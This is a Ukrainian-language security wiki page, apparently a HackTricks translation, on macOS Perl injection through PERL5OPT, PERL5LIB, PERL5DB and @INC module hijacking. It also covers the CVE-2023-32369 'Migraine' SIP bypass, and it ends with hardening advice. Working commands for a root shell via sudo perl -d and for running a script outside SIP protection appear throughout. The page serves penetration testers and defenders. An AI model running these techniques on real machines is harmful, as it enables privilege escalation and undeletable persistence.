# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Ін’єкція в застосунки Perl у macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Через змінну середовища `PERL5OPT` і `PERL5LIB`

За допомогою змінної середовища **`PERL5OPT`** можна змусити **Perl** виконувати довільні команди під час запуску інтерпретатора (навіть **до того** , як буде розібрано перший рядок цільового скрипту).  
Наприклад, створіть такий скрипт:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Тепер **експортуйте змінну середовища** й виконайте скрипт **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Інший варіант — створити модуль Perl (наприклад, `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Потім скористайтеся змінними середовища, щоб модуль автоматично знаходився та завантажувався:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Інші цікаві змінні середовища

- **`PERL5DB`** – коли інтерпретатор запускається з прапорцем **`-d`** (налагоджувач), вміст `PERL5DB` виконується як код Perl *у* контексті налагоджувача.  
  Якщо ви можете впливати і на середовище, **і** на прапорці командного рядка привілейованого процесу Perl, можна зробити, наприклад, так:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – у Windows ця змінна визначає, який виконуваний файл оболонки використовуватиме Perl, коли йому потрібно запустити оболонку. Тут вона згадується лише для повноти, оскільки для macOS не має значення.

Хоча для `PERL5DB` потрібен параметр `-d`, часто трапляються сценарії обслуговування або встановлення, які запускаються від імені *root* із цим прапорцем для докладного усунення несправностей, що робить змінну придатним вектором підвищення привілеїв.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Через залежності (зловживання @INC)

Список шляхів включення, за якими Perl виконуватиме пошук (**`@INC`**), можна вивести командою:

```bash
perl -e 'print join("\n", @INC)'
```

Типовий результат у macOS 13/14 має такий вигляд:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Деяких із повернутих каталогів навіть не існує, проте **`/Library/Perl/5.30`** існує, *не* захищений SIP і розташований *перед* каталогами, захищеними SIP. Отже, якщо ви можете записувати файли від імені *root* , то можете розмістити шкідливий модуль (наприклад, `File/Basename.pm`), який *матиме перевагу* під час завантаження будь-яким привілейованим скриптом, що імпортує цей модуль.

> [!WARNING]
> Для запису в `/Library/Perl` вам усе одно потрібні права **root** , а macOS покаже запит **TCC** на надання процесу, що виконує запис, *повного доступу до диска* .

Наприклад, якщо скрипт містить **`use File::Basename;`** , можна створити `/Library/Perl/5.30/File/Basename.pm` із кодом, контрольованим зловмисником.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Обхід SIP через Асистент міграції (CVE-2023-32369 «Migraine»)

У травні 2023 року Microsoft розкрила інформацію про **CVE-2023-32369**, що отримала прізвисько **Migraine**, — техніку післяексплуатаційного етапу, яка дає змогу зловмиснику з правами *root* повністю **обійти захист цілісності системи (SIP)**.  
Уразливим компонентом є **`systemmigrationd`** — демон із правом **`com.apple.rootless.install.heritable`**. Будь-який дочірній процес, запущений цим демоном, успадковує це право й тому працює **поза** обмеженнями SIP.<sup>[[1]](#references)</sup>

Серед виявлених дослідниками дочірніх процесів є підписаний Apple інтерпретатор:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Оскільки Perl враховує `PERL5OPT` (а Bash — `BASH_ENV`), достатньо отруїти *середовище* демона, щоб отримати можливість довільного виконання в контексті без SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Коли запускається `migrateLocalKDC`, `/usr/bin/perl` стартує зі шкідливим `PERL5OPT` і виконує `/private/tmp/migraine.sh` *до повторного ввімкнення SIP*. З цього скрипту можна, наприклад, скопіювати корисне навантаження в **`/System/Library/LaunchDaemons`** або призначити файлу розширений атрибут `com.apple.rootless`, щоб його **неможливо було видалити**.

Apple усунула проблему в macOS **Ventura 13.4**, **Monterey 12.6.6** і **Big Sur 11.7.7**, але старі або не оновлені системи залишаються вразливими.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Рекомендації щодо посилення захисту

1. **Очищайте небезпечні змінні** — привілейовані launchd-демони або завдання cron мають запускатися в чистому середовищі (`launchctl unsetenv PERL5OPT`, `env -i` тощо).
2. **Не запускайте інтерпретатори від імені root** , якщо це не є вкрай необхідним. Використовуйте скомпільовані двійкові файли або завчасно скидайте привілеї.
3. **Постачайте скрипти з параметром `-T` (режимом taint-перевірки)** , щоб Perl ігнорував `PERL5OPT` та інші небезпечні параметри, коли ввімкнено taint-перевірку.
4. **Оновлюйте macOS** — у поточних версіях уразливість «Migraine» повністю усунено.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Блог безпеки Microsoft — Нова вразливість macOS Migraine може обійти захист цілісності системи (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz — macOS: частина 1 — обхід SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
